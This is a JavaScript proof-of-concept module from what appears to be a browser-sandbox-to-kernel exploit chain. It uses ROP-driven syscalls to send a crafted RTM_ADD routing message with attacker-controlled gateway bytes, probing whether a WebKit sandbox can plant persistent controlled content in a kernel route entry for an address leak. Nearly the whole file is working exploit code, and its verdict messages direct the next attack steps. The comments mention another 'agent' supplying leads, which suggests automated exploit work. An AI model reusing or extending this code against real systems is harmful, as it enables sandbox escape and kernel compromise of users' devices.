// RTM_ADD reachability (agent A's reclaim-free linchpin lead): can the WebKit sandbox install a
// route with an attacker-chosen gateway sockaddr? If so, that sockaddr is PERSISTENT attacker-
// controlled content in a kernel rtentry whose VA leaks in a STABLE F12 DMAP slot — a controlled-
// content kernel VA with NO reclaim race (sidesteps the non-LIFO 2048 zone). RISK: RTM_ADD usually
// needs PRIV_NET_ROUTE -> EPERM from a sandbox. Decisive signal: errno==EPERM(1) => gated/dead;
// anything else (success, or a routing error like ENETUNREACH) => the privilege gate is OPEN and we
// can craft a valid controlled route. True errno via in-ROP UDP self-loopback carrier.
// Read-only (adds at most one host route; harmless, removable). Lint: ./lint.sh.

function poc_syscall(id, args = []) { return { rax: id, address: native_context.targets.syscall_wrapper, args: args }; }
function errname(n) {
  const m = { '0': 'OK', '1': 'EPERM', '3': 'ESRCH', '13': 'EACCES', '17': 'EEXIST', '22': 'EINVAL', '47': 'EAFNOSUPPORT', '48': 'EADDRINUSE', '49': 'EADDRNOTAVAIL', '50': 'ENETDOWN', '51': 'ENETUNREACH', '65': 'EHOSTUNREACH' };
  return m['' + n] || `errno=${n}`;
}

const AF_ROUTE = 17, SOCK_RAW = 3, RTM_VERSION = 5, RTM_ADD = 1;
const RTF_UP = 0x1, RTF_GATEWAY = 0x2, RTF_HOST = 0x4;
const RTA_DST = 0x1, RTA_GATEWAY = 0x2, RTA_NETMASK = 0x4;
const RTM_HDR = 0x98, RTM_SEQ_MAGIC = 0x13371337;
const SYS_WRITE = 0x4, SYS_RECVFROM = 0x1d, SYS_SOCKET = 0x61, SYS_BIND = 0x68, SYS_SENDTO = 0x85;
const PORT = 0x3039;
// AF_INET, SOCK_DGRAM from core.js.

let st = null;

function poc_run() {
  const backing = native_context.stage.backing;

  const dst_off = RTM_HDR, gw_off = dst_off + 0x10, nm_off = gw_off + 0x10;
  const msglen = nm_off + 0x10; // 0xc8
  const msg = malloc(msglen);
  for (let i = 0; i < msglen; i += 8) write64(msg + i, 0n);
  write16(msg + 0x00, msglen);
  write8(msg + 0x02, RTM_VERSION); write8(msg + 0x03, RTM_ADD);
  write32(msg + 0x08, RTF_UP | RTF_GATEWAY | RTF_HOST);
  write32(msg + 0x0c, RTA_DST | RTA_GATEWAY | RTA_NETMASK);
  write32(msg + 0x14, RTM_SEQ_MAGIC);
  // DST 10.0.0.99
  write8(msg + dst_off + 0, 0x10); write8(msg + dst_off + 1, AF_INET);
  write32(msg + dst_off + 4, 0x6300000a);
  // GATEWAY 127.0.0.1 + marker 0xdeadbeef in sin_zero (attacker-controlled bytes)
  write8(msg + gw_off + 0, 0x10); write8(msg + gw_off + 1, AF_INET);
  write32(msg + gw_off + 4, 0x0100007f);
  write32(msg + gw_off + 8, 0xdeadbeef);
  // NETMASK 255.255.255.255 (host route)
  write8(msg + nm_off + 0, 0x10); write8(msg + nm_off + 1, AF_INET);
  write32(msg + nm_off + 4, 0xffffffff);

  const sa = malloc(16);
  for (let i = 0; i < 16; i++) write8(sa + i, 0);
  write8(sa + 0, 16); write8(sa + 1, AF_INET);
  write8(sa + 2, (PORT >> 8) & 0xff); write8(sa + 3, PORT & 0xff);
  write8(sa + 4, 0x7f); write8(sa + 7, 0x01);
  const scratch = malloc(8); write32(scratch, 0x5a5a5a5a);

  st = { backing, scratch_off: scratch - backing };

  const usock = poc_syscall(SYS_SOCKET, [AF_INET, SOCK_DGRAM, 0]);
  const ubind = poc_syscall(SYS_BIND, [0, sa, 16]);
  const rsock = poc_syscall(SYS_SOCKET, [AF_ROUTE, SOCK_RAW, 0]);
  const w = poc_syscall(SYS_WRITE, [0, msg, msglen]);
  const errcall = { address: native_context.targets.errno_fn, args: [] };
  const csend = poc_syscall(SYS_SENDTO, [0, 0, 4, 0, sa, 16]);
  const crecv = poc_syscall(SYS_RECVFROM, [0, scratch, 4, 0, 0, 0]);

  usock.forward = [{ to: ubind, arg: 0 }, { to: csend, arg: 0 }, { to: crecv, arg: 0 }];
  rsock.forward = [{ to: w, arg: 0 }];
  errcall.forward = [{ to: csend, arg: 1 }];

  // slots: 0 getpid,1 usock,2 ubind,3 rsock,4 w,5 errno_ptr,6 csend,7 crecv
  st.usock = 1; st.ubind = 2; st.rsock = 3; st.w = 4; st.crecv = 7;
  return [usock, ubind, rsock, w, errcall, csend, crecv];
}

function res32(i) { return stage_view.getInt32(RESULT_OFF + i * 8, true); }

function poc_main() {
  if (!st) { beacon('RTA', 'state missing'); flush_beacons(); return; }
  const us = res32(st.usock), ub = res32(st.ubind), rs = res32(st.rsock), w = res32(st.w);
  const carrier_ok = us >= 0 && ub === 0 && res32(st.crecv) === 4;
  const errno_val = stage_view.getUint32(st.scratch_off, true) >>> 0;
  beacon('RTA', `usock=${us} ubind=${ub} rsock=${rs} rtm_add_write=${w} errno=${carrier_ok ? errno_val + '(' + errname(errno_val) + ')' : 'CARRIER-FAIL'}`);
  flush_beacons();

  let v;
  if (w >= 0) v = `RTM_ADD ACCEPTED (write ret ${w}) — sandbox CAN install routes. Agent A's reclaim-free linchpin is LIVE: craft a route with controlled gateway/netmask bytes, RTM_GET it to leak the persistent rtentry VA (stable DMAP slot) = controlled-content kernel VA, no reclaim race.`;
  else if (!carrier_ok) v = `write=-1 but carrier failed (us=${us} ub=${ub}) — can't read errno; fix carrier and retry.`;
  else if (errno_val === 1) v = `EPERM — RTM_ADD is privilege-gated (PRIV_NET_ROUTE); route-install linchpin is DEAD from the sandbox. Fall back to +0x88 reclaim grooming or F7 minimal-VA.`;
  else v = `write=-1 errno=${errname(errno_val)} — NOT EPERM, so the privilege gate is OPEN; the add failed for a craftable reason (routing/addr). Adjust the route (gateway on a connected net, flags) to get a valid persistent controlled rtentry. Linchpin path VIABLE.`;
  beacon('RTA', `VERDICT ${v}`);
  flush_beacons();
}
